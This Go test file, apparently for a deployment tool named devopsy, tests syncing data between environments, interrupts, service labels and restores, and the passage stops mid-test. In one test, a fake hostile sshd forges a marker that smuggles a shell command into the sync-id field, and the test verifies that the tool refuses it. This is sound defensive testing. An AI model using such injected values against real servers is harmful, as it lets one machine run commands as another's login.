	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho partial\ntouch \"$FAKE_STARTED\"\nexec sleep 20\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\necho \"IMPORT RAN $(cat)\"\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	s.labels("FAKE_DB=stream+own")

	// Output to a file: the export's sleep, orphaned, keeps a pipe open.
	outFile, err := os.CreateTemp(t.TempDir(), "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_STARTED="+started)
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); ; {
		if _, err := os.Stat(started); err == nil {
			break
		}
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			t.Fatalf("the export never started:\n%s", readString(outFile.Name()))
		}
		time.Sleep(50 * time.Millisecond)
	}
	start := time.Now()
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	out := readString(outFile.Name())
	if cmd.ProcessState.ExitCode() == 0 || time.Since(start) > 15*time.Second || !strings.Contains(out, "stopping the copy from @devopsy@one:prod, then aborting") || strings.Contains(out, "deploy in shop-dev") || strings.Contains(out, "IMPORT RAN") || !strings.Contains(out, "export db: interrupted: nothing imported") {
		t.Fatalf("interrupt (%d, %s):\n%s", cmd.ProcessState.ExitCode(), time.Since(start), out)
	}
	// The parent comes back; the child, whose rsync had gone, holds a
	// partial copy and stays down.
	restored := "shop-prod compose -f " + filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml") + " start db"
	for !strings.Contains(readString(s.log), restored) || !fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		if time.Since(start) > 10*time.Second {
			t.Fatalf("prod not restored, or dev not marked partial:\n%s\n%s", readString(s.log), readString(outFile.Name()))
		}
		time.Sleep(100 * time.Millisecond)
	}
	if strings.Contains(readString(s.log), "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" start db") {
		t.Errorf("the child restored on a partial copy:\n%s", readString(s.log))
	}
	// A spool is named by its sync (remote.StreamSpool).
	if spools, _ := filepath.Glob(filepath.Join(s.root, "shop", "dev", ".devopsy-sync.stream.db*")); len(spools) > 0 {
		t.Errorf("the spool of an interrupted export stays: %v", spools)
	}
}

// Interrupted before the copy (here in the child's prepare), devopsy
// answers cancel and waits, as for a release: the holder finishes in the
// session, which shows it, nothing is copied and the child is no partial
// copy, its sync cancelled.
func TestSyncInterruptPrepare(t *testing.T) {
	t.Parallel()
	s, host := activitySetup(t)
	started := filepath.Join(t.TempDir(), "started")
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "prepare"), "#!/bin/sh\nif [ \"$1\" = child ] && [ -n \"${FAKE_STARTED:-}\" ]; then touch \"$FAKE_STARTED\"; sleep 2; fi\n", 0o755)
	write(t, filepath.Join(caps, "finish"), "#!/bin/sh\necho \"finished $1 $2\"\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()

	outFile, err := os.CreateTemp(t.TempDir(), "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "FAKE_STARTED="+started)
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); ; {
		if _, err := os.Stat(started); err == nil {
			break
		}
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			t.Fatalf("the prepare never started:\n%s", readString(outFile.Name()))
		}
		time.Sleep(50 * time.Millisecond)
	}
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	out := readString(outFile.Name())
	dev := filepath.Join(s.root, "shop", "dev")
	if cmd.ProcessState.ExitCode() != 130 || !strings.Contains(out, "aborting the sync into @dev") || !strings.Contains(out, "finished child abort") || strings.Contains(out, "copying @") || strings.Contains(out, "deploy in shop-dev") {
		t.Fatalf("interrupt (%d):\n%s", cmd.ProcessState.ExitCode(), out)
	}
	if strings.Contains(readString(filepath.Join(dev, ".devopsy-sync.log")), "no answer") || fileExists(filepath.Join(dev, remote.SyncIncompleteFile)) {
		t.Errorf("the holder lost its session, or marked dev:\n%s", readString(filepath.Join(dev, ".devopsy-sync.log")))
	}
	ls := activityLines(t, host)
	if end := ls[len(ls)-1]; end.Kind != activity.KindSync || end.Result != activity.ResultCancelled || !strings.Contains(out, "interrupted before anything was copied: what the sync stopped starts again") {
		t.Errorf("the holder's end: %s %s, want sync cancelled:\n%s", end.Kind, end.Result, out)
	}

	// Across servers, interrupted in the copy before its first receive session (starting the
	// parent's rsync daemon): nothing reached the child, so the push ends cancelled too.
	write(t, filepath.Join(caps, "prepare"), "#!/bin/sh\n", 0o755)
	waiting := filepath.Join(t.TempDir(), "daemon")
	before := len(ls)
	cmd = exec.Command(binary, "@devopsy@two:dev", "--sync", "--yes")
	cmd.Dir = s.project
	cmd.Env = append(append([]string{}, s.env...), "DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock", "FAKE_RUN_WAIT="+waiting, "FAKE_RUN_WAIT_ON=-daemon ")
	cmd.Stdin = strings.NewReader("")
	if err := outFile.Truncate(0); err != nil {
		t.Fatal(err)
	}
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); !fileExists(waiting); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			t.Fatalf("the daemon never started:\n%s", readString(outFile.Name()))
		}
	}
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	write(t, waiting+".go", "", 0o644)
	got := strings.Join(opsSummary(t, activityLines(t, host)[before:], 0), "\n")
	if want := "sync start | push start | push end cancelled exit=130 | sync end cancelled exit=1"; got != want {
		t.Errorf("a push interrupted before its first receive session (%d):\n%s\nwant:\n%s\n%s", cmd.ProcessState.ExitCode(), got, want, readString(outFile.Name()))
	}
}

// Labels opt in: without any, nothing is copied or touched; a sync stops
// on each side its own services (devopsy.data.stop=own) and what depends
// on them, the child its import ones too, and restores what was stopped.
func TestSyncLabels(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()

	out, code := s.run([]string{"FAKE_APP=none", "FAKE_DB=none"}, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(out, "nothing to sync: no service has data a copy carries (devopsy.data=true, devopsy.data.copy not none)") || !strings.Contains(out, "deploy in shop-dev") ||
		strings.Contains(docker, " stop ") || strings.Contains(docker, "rsync") {
		t.Fatalf("no labels (%d):\n%s\n%s", code, out, docker)
	}

	// db own, app depending on it: both down on both sides, said with
	// why, in one compose stop.
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	rest := out
	for _, want := range []string{"devopsy: stopping db (own) and app (depends on db)", "devopsy: copying", "devopsy: stopping db (own) and app (depends on db)", "rsync mnt/db", "rsync mnt/storage", "devopsy: starting db and app", "devopsy: starting db and app", "deploy in shop-dev"} {
		i := strings.Index(rest, want)
		if code != 0 || i < 0 {
			t.Fatalf("missing %q in order (%d):\n%s", want, code, out)
		}
		rest = rest[i+len(want):]
	}
	if strings.Count(docker, " stop db app\n") != 2 || strings.Contains(docker, "pause") {
		t.Errorf("db and its app stopped:\n%s", docker)
	}
	// Both own: the union, one compose stop, Compose orders them.
	out, code = s.run([]string{"FAKE_APP=mnt+own"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || strings.Count(out, "devopsy: stopping db (own) and app (own)") != 2 || strings.Count(docker, " stop db app\n") != 2 {
		t.Errorf("both stopped (%d):\n%s\n%s", code, out, docker)
	}
	// An app labeled import: down on the child, where data is imported,
	// running on the parent, which only exports.
	out, code = s.run([]string{"FAKE_APP=mnt+import", "FAKE_DB=mnt"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || strings.Count(out, "devopsy: stopping app (import)") != 1 || !strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" stop app\n") || strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" stop") {
		t.Errorf("an import app (%d):\n%s\n%s", code, out, docker)
	}

	// A db down before the sync (a maintenance stop) stays down: restoring
	// brings back what was recorded, and the record goes afterwards. Its
	// running app still stops with it.
	out, code = s.run([]string{"FAKE_DB_DOWN=1"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || strings.Contains(out, "stopping db") || !strings.Contains(out, "stopping app (depends on db)") || strings.Contains(out, "starting db") || strings.Contains(docker, "start db") {
		t.Errorf("db down before the sync (%d):\n%s\n%s", code, out, docker)
	}
	// A db in a restart loop (an aborted copy left its datadir half
	// written) is stopped like a running one: the parent's guard counts
	// it as running.
	out, code = s.run([]string{"FAKE_DB_DOWN=1", "FAKE_DB_RESTARTING=1"}, "@dev", "--sync", "--yes")
	s.logs()
	if code != 0 || strings.Count(out, "stopping db") != 2 || strings.Count(out, "starting db") != 2 {
		t.Errorf("db restarting before the sync (%d):\n%s", code, out)
	}
	for _, env := range []string{"prod", "dev"} {
		if _, err := os.Stat(filepath.Join(s.root, "shop", env, ".devopsy-sync.services")); err == nil {
			t.Errorf("%s: the record of services to restore stays", env)
		}
	}
	// finish alone, in a current release: with a record it restores what
	// the record says; without one (a lost file) the child side's set.
	// On abort, the streams' spools go.
	record := filepath.Join(s.root, "shop", "dev", ".devopsy-sync.services")
	finish := func(answer string) (string, string) {
		t.Helper()
		cmd := exec.Command(binary, "--sync-services", "finish", answer)
		cmd.Dir = filepath.Join(s.root, "shop", "dev", "current")
		// PWD as a shell's cd leaves it: the record lives next to current.
		// db is down: what a restore starts, or not, by the record.
		cmd.Env = append(append([]string{}, s.env...), "COMPOSE_PROJECT_NAME=shop-dev", "PWD="+cmd.Dir, "FAKE_DB_DOWN=1")
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("finish: %v\n%s", err, out)
		}
		docker, _ := s.logs()
		return string(out), docker
	}
	// A one-off of db still running (an import's run --rm) is not db:
	// db, stopped by the sync, starts.
	write(t, record, "stop db sync.1\n", 0o644)
	write(t, s.log+".shop-dev", "FAKE_ONEOFF=db\n", 0o644)
	if out, docker := finish("go"); !strings.Contains(docker, "start db") {
		t.Errorf("finish beside a one-off:\n%s\n%s", out, docker)
	}
	write(t, s.log+".shop-dev", "", 0o644)
	write(t, record, "stop other sync.1\n", 0o644)
	if out, docker := finish("go"); strings.Contains(docker, "start db") {
		t.Errorf("finish with a record:\n%s\n%s", out, docker)
	}
	if _, err := os.Stat(record); err == nil {
		t.Errorf("the record stays after finish")
	}
	// Spools are one per sync (its id in the name): one left at finish is
	// stale, an earlier sync's, and goes whatever the word.
	spool := filepath.Join(s.root, "shop", "dev", ".devopsy-sync.stream.db.1.2")
	write(t, spool, "partial\n", 0o600)
	if out, docker := finish("go"); !strings.Contains(docker, "start db") {
		t.Errorf("finish without a record:\n%s\n%s", out, docker)
	}
	if _, err := os.Stat(spool); err == nil {
		t.Errorf("finish go left a stale spool")
	}
	write(t, spool, "partial\n", 0o600)
	finish("abort")
	if _, err := os.Stat(spool); err == nil {
		t.Errorf("finish abort left a spool")
	}
	cmd := exec.Command(binary, "--sync-services", "finish")
	cmd.Dir = filepath.Join(s.root, "shop", "dev", "current")
	cmd.Env = s.env
	if out, err := cmd.CombinedOutput(); err == nil || !strings.Contains(string(out), "usage: devopsy --sync-services prepare [first] | finish go|abort") {
		t.Errorf("finish without an answer: %v\n%s", err, out)
	}

	// An app with data mounting mnt whole is refused where labels are
	// read, before anything stops: mnt whole is no entry.
	out, code = s.run([]string{"FAKE_APP_MOUNT=", "FAKE_DB=none"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "service app: devopsy.data=true mounts ./mnt whole: mount its entries (./mnt/<name>)") || strings.Contains(docker, " stop ") || strings.Contains(docker, "rsync") {
		t.Errorf("mnt whole (%d):\n%s\n%s", code, out, docker)
	}
	// A value devopsy does not know is an error, before anything stops,
	// on the child alone too: its prepare refuses.
	out, code = s.run([]string{"FAKE_APP=pause"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "service app: devopsy.data=pause: true or false") || strings.Contains(docker, " stop ") {
		t.Errorf("unknown value (%d):\n%s\n%s", code, out, docker)
	}
	write(t, s.log+".shop-dev", "FAKE_APP=pause\n", 0o644)
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code == 0 || !strings.Contains(out, "service app: devopsy.data=pause: true or false") || strings.Contains(docker, " stop ") || parentChanged(docker) {
		t.Errorf("an unknown value on the child (%d):\n%s\n%s", code, out, docker)
	}
	os.Remove(s.log + ".shop-dev")
}

// What a sync stopped comes back when a later sync completes, as its
// record says, whatever the labels say by then (a label from an inherited
// variable can change in that sync): db, stopped by a sync left
// partial, starts once a sync completes, labeled own or not.
func TestSyncRestoresRecordedStops(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	if out, code := s.run([]string{"FAIL_RSYNC=23"}, "@dev", "--sync", "--yes"); code == 0 || !strings.Contains(out, "db and app stay down") {
		t.Fatalf("a cut copy (%d):\n%s", code, out)
	}
	s.labels("FAKE_DB=mnt")
	defer s.labels("")
	s.logs()
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	if code != 0 || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Fatalf("the sync that completes it (%d):\n%s", code, out)
	}
	if stopped := readString(s.log + ".stopped.shop-dev"); slices.Contains(strings.Fields(stopped), "db") {
		t.Errorf("db, stopped by the cut sync, stays down after a complete one:\n%s", out)
	}
}

// A service the parent rsyncs that the child leaves running (custom, no
// copy or no label there) fails the push before the parent stops
// anything: the child restores its services; volumes on the child says
// running is fine.
func TestSyncMismatch(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	write(t, filepath.Join(s.dot, "capabilities", "data", "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	for _, label := range []string{"stream", "none", "keep"} {
		write(t, s.log+".shop-dev", "FAKE_DB="+label+"\nFAKE_APP=mnt+own\n", 0o644)
		out, code := s.run(nil, "@dev", "--sync", "--yes")
		docker, _ := s.logs()
		want := "copied as devopsy.data.copy=custom"
		if label != "stream" {
			want = "copied as nothing (no data, or devopsy.data.copy=none)"
		}
		if code == 0 || !strings.Contains(out, "devopsy: error: the child's data labels do not match the parent's: nothing changed\ndevopsy: | the child's db is running, "+want+", and mnt/db would change under it: the parent copies it for db (devopsy.data.copy=volumes)\n") ||
			strings.Contains(out, "deploy in shop-dev") || parentChanged(docker) || !strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" --profile * config") ||
			strings.Contains(docker, "rsync") || !strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" start app") {
			t.Errorf("child db %s (%d):\n%s\n%s", label, code, out, docker)
		}
	}
	write(t, s.log+".shop-dev", "FAKE_DB=mnt\n", 0o644)
	out, code := s.run(nil, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(out, "deploy in shop-dev") || !strings.Contains(docker, "/src/db/ /dst/db/") {
		t.Errorf("child db rsync (%d):\n%s\n%s", code, out, docker)
	}
	// A stream on one side only is refused before the parent stops
	// anything, either way round, with the way out: an inherited label
	// needs --inherit before the sync, which only writes it after the copy.
	write(t, filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "capabilities", "data", "export"), "#!/bin/sh\necho dump\n", 0o755)
	inherit := "label it alike on both sides (a variable the parent's inherit: names keeps them so; the child's own shared/.env wins over it)"
	for _, c := range []struct{ prod, dev, want string }{
		{"FAKE_DB=stream", "FAKE_DB=mnt+own", "devopsy: | the parent streams db (devopsy.data.copy=custom) and the child copies it as devopsy.data.copy=volumes: its import would refuse it\n"},
		{"FAKE_DB=mnt+own", "FAKE_DB=stream+own", "devopsy: | the child streams db (devopsy.data.copy=custom) and the parent copies it as files (devopsy.data.copy=volumes): its import would never run\n"},
	} {
		write(t, s.log+".shop-prod", c.prod+"\n", 0o644)
		write(t, s.log+".shop-dev", c.dev+"\n", 0o644)
		out, code = s.run(nil, "@dev", "--sync", "--yes")
		docker, _ = s.logs()
		if code == 0 || !strings.Contains(out, c.want) || !strings.Contains(out, inherit) || strings.Contains(out, "deploy in shop-dev") ||
			strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" stop") || strings.Contains(docker, "rsync -a") ||
			!strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" start db") {
			t.Errorf("prod %s, dev %s (%d):\n%s\n%s", c.prod, c.dev, code, out, docker)
		}
	}
	s.labels("")
}

// The child's list (name, label as <copy>+<stop word>, state, entries,
// and the import mark's service), and the guard on it: only a running
// service not copied as volumes conflicts; a stop word differing between
// the sides is named.
func TestChildServicesParse(t *testing.T) {
	t.Parallel()
	// The last service mounts nothing: its line ends in a tab.
	got, mark, restore := parseChildServices("app\tvolumes+import\texited\tstorage\ndb\tcustom+never\trunning\tdb\nworker\tnone+never\trunning\tdb\n!import\tdb\nbad\ncache\tnone+never\tnone\t\n!restore\tdb\tdb\tdbdata\n")
	if len(restore) != 1 || restore[0].Name != "db" || strings.Join(restore[0].Dirs, " ") != "db" || strings.Join(restore[0].Volumes, " ") != "dbdata" {
		t.Errorf("a restore's mark: %+v", restore)
	}
	want := []childService{
		{Name: "app", Copy: "volumes", Stop: "import", State: "exited", Dirs: []string{"storage"}},
		{Name: "db", Copy: "custom", Stop: "never", State: "running", Dirs: []string{"db"}},
		{Name: "worker", Copy: "none", Stop: "never", State: "running", Dirs: []string{"db"}},
		{Name: "cache", Copy: "none", Stop: "never", State: "none"},
	}
	if len(got) != len(want) || mark != "db" {
		t.Fatalf("parsed: %+v %q", got, mark)
	}
	for i := range want {
		if got[i].Name != want[i].Name || got[i].Copy != want[i].Copy || got[i].Stop != want[i].Stop || got[i].State != want[i].State || strings.Join(got[i].Dirs, " ") != strings.Join(want[i].Dirs, " ") {
			t.Errorf("%d: %+v, want %+v", i, got[i], want[i])
		}
	}
	parent := []cli.SyncService{{Name: "db", Copy: cli.CopyVolumes, Stop: cli.StopOwn, Dirs: []string{"db"}, HasData: true}, {Name: "app", Copy: cli.CopyVolumes, Stop: cli.StopNever, HasData: true}}
	conflicts := syncConflicts(parent, got)
	// db (custom, running) and worker (no copy, running) conflict; the
	// stopped app does not.
	if len(conflicts) != 2 || !strings.Contains(conflicts[0], "the child's db is running, copied as devopsy.data.copy=custom") || !strings.Contains(conflicts[1], "the child's worker is running, copied as nothing (no data, or devopsy.data.copy=none)") {
		t.Errorf("conflicts: %q", conflicts)
	}
	if m := streamMismatches(parent, nil, got); len(m) != 1 || !strings.Contains(m[0], "the child streams db (devopsy.data.copy=custom) and the parent copies it as files (devopsy.data.copy=volumes)") {
		t.Errorf("mismatches: %q", m)
	}
	if m := streamMismatches([]cli.SyncService{{Name: "db", Copy: cli.CopyCustom}}, []string{"db", "gone"}, got); len(m) != 1 || !strings.Contains(m[0], "the child has no service gone") {
		t.Errorf("stream mismatches: %q", m)
	}
	if m := stopMismatches(parent, got); len(m) != 2 || m[0] != "app is devopsy.data.stop=never on the parent and import on the child, which stops it by its own" || !strings.HasPrefix(m[1], "db is devopsy.data.stop=own on the parent and never") {
		t.Errorf("stop mismatches: %q", m)
	}
	// The seventh field: a service whose entries and volumes the child
	// shares with the parent by reflinks; a list without it shares none.
	shared, _, _ := parseChildServices("app\tvolumes+never\trunning\tstorage\t\tuploads\treflink\ndb\tvolumes+own\trunning\tdb\t\t\t\n")
	if got := childShares(shared); len(got) != 2 || !got["storage"] || !got["uploads"] {
		t.Errorf("shares: %v", got)
	}
	if got := childShares(want); len(got) != 0 {
		t.Errorf("shares without the field: %v", got)
	}
	// The child's own uids, its list's line, which a copy into it maps to; a list without
	// them refuses the copy, which would otherwise map to no one's uid.
	if m, err := parseChildUIDs("!uids\t2000000123\t1900000456\napp\tvolumes+never\trunning\tstorage\n"); err != nil || m != (uids.Map{Env: 2000000123, Project: 1900000456}) {
		t.Errorf("the child's uids: %+v %v", m, err)
	}
	for _, list := range []string{"app\tvolumes+never\trunning\tstorage\n", "!uids\t2000000123\n", "!uids\tx\t1\n"} {
		if m, err := parseChildUIDs(list); err == nil {
			t.Errorf("%q: %+v", list, m)
		}
	}
	if got, _, _ := parseChildServices("!uids\t2000000123\t1900000456\n"); len(got) != 0 {
		t.Errorf("the uids line taken for a service: %+v", got)
	}
}

// Interrupted during the copy, the parent's push stops at once, though
// its session outlives devopsy's ssh: the closed stdin tells it. It
// removes the rsync container, restores its services, and never runs the
// export of the stream services.
//
// Not parallel: it checks the parent restores within 10 s of the interrupt.
func TestSyncInterruptCopy(t *testing.T) {
	s := newSyncSetup(t)
	tmp := t.TempDir()
	started, pushed := filepath.Join(tmp, "started"), filepath.Join(tmp, "pushed")
	write(t, filepath.Join(s.dot, "capabilities", "data", "export"), "#!/bin/sh\ntouch \"$FAKE_PUSHED\"\n", 0o755)
	write(t, filepath.Join(s.dot, "capabilities", "data", "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	// A long log the cut trims first, so a word said at the cut lands while the parent is
	// still trimming: it reaches the log all the same.
	syncLogPath := filepath.Join(s.root, "shop", "prod", ".devopsy-sync.log")
	write(t, syncLogPath, strings.Repeat("devopsy: an earlier sync's line\n", 1000*remote.SyncLogLines), 0o644)

	outFile, err := os.CreateTemp(tmp, "out")
	if err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(binary, "@dev", "--sync", "--yes")
	cmd.Dir = s.project
	s.labels("FAKE_APP=mnt+own\nFAKE_DB=stream")
	cmd.Env = append(append([]string{}, s.env...), "FAKE_SLOW_RSYNC="+started, "FAKE_PUSHED="+pushed, "FAKE_SSH_DETACH=1")
	cmd.Stdin = strings.NewReader("")
	cmd.Stdout, cmd.Stderr = outFile, outFile
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); ; {
		if _, err := os.Stat(started); err == nil {
			break
		}
		if time.Since(start) > startWait {
			_ = cmd.Process.Kill()
			t.Fatalf("the copy never started:\n%s\n%s", readString(outFile.Name()), readString(s.log))
		}
		time.Sleep(50 * time.Millisecond)
	}
	start := time.Now()
	_ = cmd.Process.Signal(syscall.SIGTERM)
	_ = cmd.Wait()
	if cmd.ProcessState.ExitCode() == 0 {
		t.Fatalf("interrupted sync succeeded:\n%s", readString(outFile.Name()))
	}
	restored := "shop-prod compose -f " + filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml") + " start app"
	for !strings.Contains(readString(s.log), restored) {
		if time.Since(start) > 10*time.Second {
			t.Fatalf("the parent did not restore in time:\n%s\n%s", readString(s.log), readString(outFile.Name()))
		}
		time.Sleep(100 * time.Millisecond)
	}
	// The parent's end, within the restore's bound: the rsync container removed, and in its
	// log, where its words go once its session is cut, the entry cut and what it did after.
	cutWord := "devopsy: mnt/storage is half copied: what runs on it waits for a sync that completes it"
	ended := func() bool {
		log := readString(syncLogPath)
		return strings.Contains(readString(s.log), "rm -f devopsy-sync-") && strings.Contains(log, cutWord) &&
			strings.Contains(log, ": the sync's session is gone: restoring what was stopped") && strings.Contains(log, "devopsy: starting app")
	}
	for !ended() {
		if time.Since(start) > 10*time.Second {
			log := readString(syncLogPath)
			t.Fatalf("the parent's end (rsync removed, the entry cut and the restore in its log):\n%s\n%s\n%s", readString(s.log), log[max(0, len(log)-2000):], readString(outFile.Name()))
		}
		time.Sleep(100 * time.Millisecond)
	}
	if _, err := os.Stat(pushed); err == nil {
		t.Errorf("the capability's export ran after the interrupt")
	}
}

// The holder's session ends during the copy: the push is stopped, the
// parent restored, nothing answered, no run step.
func TestSyncHolderGone(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	started := filepath.Join(t.TempDir(), "started")
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("release (%d):\n%s", code, out)
	}
	s.logs()
	out, code := s.run([]string{"FAKE_SLOW_RSYNC=" + started, "FAKE_HOLDER_DIE=" + started}, "@dev", "--sync", "--yes")
	docker, ssh := s.logs()
	if code == 0 || !strings.Contains(out, "ended during the copy (255): stopping the copy from @devopsy@one:prod") || !strings.Contains(out, "may hold a partial copy now\ndevopsy: | to fix it:\ndevopsy: | $ devopsy @dev --sync\ndevopsy: | this shows whether it does:\ndevopsy: | $ devopsy @dev --status") || strings.Contains(out, "deploy in shop-dev") {
		t.Fatalf("holder gone (%d):\n%s\n%s\n%s", code, out, ssh, docker)
	}
	// The push outlives devopsy's session: its restore may still be
	// under way when devopsy has exited.
	restored := "shop-prod compose -f " + filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml") + " start db"
	for start := time.Now(); !strings.Contains(docker, restored); docker += readString(s.log) {
		if time.Since(start) > 10*time.Second {
			t.Fatalf("the parent was not restored:\n%s", docker)
		}
		time.Sleep(100 * time.Millisecond)
	}
	if !strings.Contains(docker, "rm -f devopsy-sync-") {
		t.Errorf("the copy was not stopped:\n%s", docker)
	}
}

// A current that is a directory (Docker recreated a restarting
// container's bind mounts under it after a failed first release removed
// the link) fails the release before the upload, with the way out.
func TestReleaseCurrentDirectory(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	current := filepath.Join(s.root, "shop", "prod", "current")
	os.Remove(current)
	if err := os.MkdirAll(filepath.Join(current, ".devopsy", "mnt"), 0o755); err != nil {
		t.Fatal(err)
	}
	out, code := s.run(nil, "@prod", "--release")
	if code == 0 || !strings.Contains(out, "current is a directory, not a link to a release") || !strings.Contains(out, "rm -rf /env/current") || strings.Contains(out, "current is now") {
		t.Errorf("release over a current directory (%d):\n%s", code, out)
	}
	// The command that takes its containers down names the environment's compose project,
	// which the release knows: copied, it runs as it is.
	if !strings.Contains(out, "$ docker compose -p shop-prod down\n") {
		t.Errorf("the way out takes down another project than shop-prod:\n%s", out)
	}
}

// A child's server that answers the holder's session with a marker of its own is never taken at
// its word for the sync's id, which the operator made: a marker naming another id ends the sync
// before any push, so nothing of the child's reaches a script on the parent's server (the push's
// same-machine marker named the id bare there: a child's server, or a project user's login on
// it, ran commands on the parent's as its login).
func TestSyncRefusesAMarkerOfAnotherID(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	env := []string{"DEVOPSY_SERVER_PROD=devopsy@one"}
	if out, code := s.run(env, "@devopsy@two:dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev release (%d):\n%s", code, out)
	}
	s.logs()
	bin := filepath.Join(filepath.Dir(s.root), "bin")
	proof := filepath.Join(filepath.Dir(s.root), "ran-on-parent")
	// The real fake under another name, and a hostile sshd on two in front of it: the holder's
	// session there prints a marker of its own, proven by a token of its own (a server's session
	// is that server's to write), and waits for the operator's answer.
	replaceFake(t, filepath.Join(bin, "fakessh.real"), syncFakeSSH)
	s.fake("fakessh", `#!/bin/sh
for a; do last=$a; done
case " $* " in *" devopsy@two "*) case "$last" in *"ready for sync in"*)
  tok=0123456789abcdef0123456789abcdef
  printf '`+report.ProofAnnounce+`%s\n' $tok >&2
  printf '\036%s:devopsy: ready for sync in %s\t%s\t%s\037%s\n' $tok /nowhere '1.abcdef; echo "on $FAKE_HOST" > `+proof+`; exit 0 #' 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEuaxIKUCdcH/5b0njntAmDSby4e2SdCbfB+x/kDNl8g,' $tok >&2
  read -r reply; echo "$reply" >`+proof+`.reply; exit 1 ;; esac ;; esac
exec "$(dirname "$0")/fakessh.real" "$@"
`)
	scripts := filepath.Join(t.TempDir(), "scripts")
	out, code := s.run(append(env, "FAKE_SSH_SCRIPTS="+scripts), "@devopsy@two:dev", "--sync", "--yes")
	if code == 0 {
		t.Errorf("a marker of another id synced:\n%s", out)
	}
	if got, err := os.ReadFile(proof); err == nil {
		t.Errorf("the child's words ran on the parent's server: %s", got)
	}
	if strings.Contains(readString(scripts), "--sync-push") {
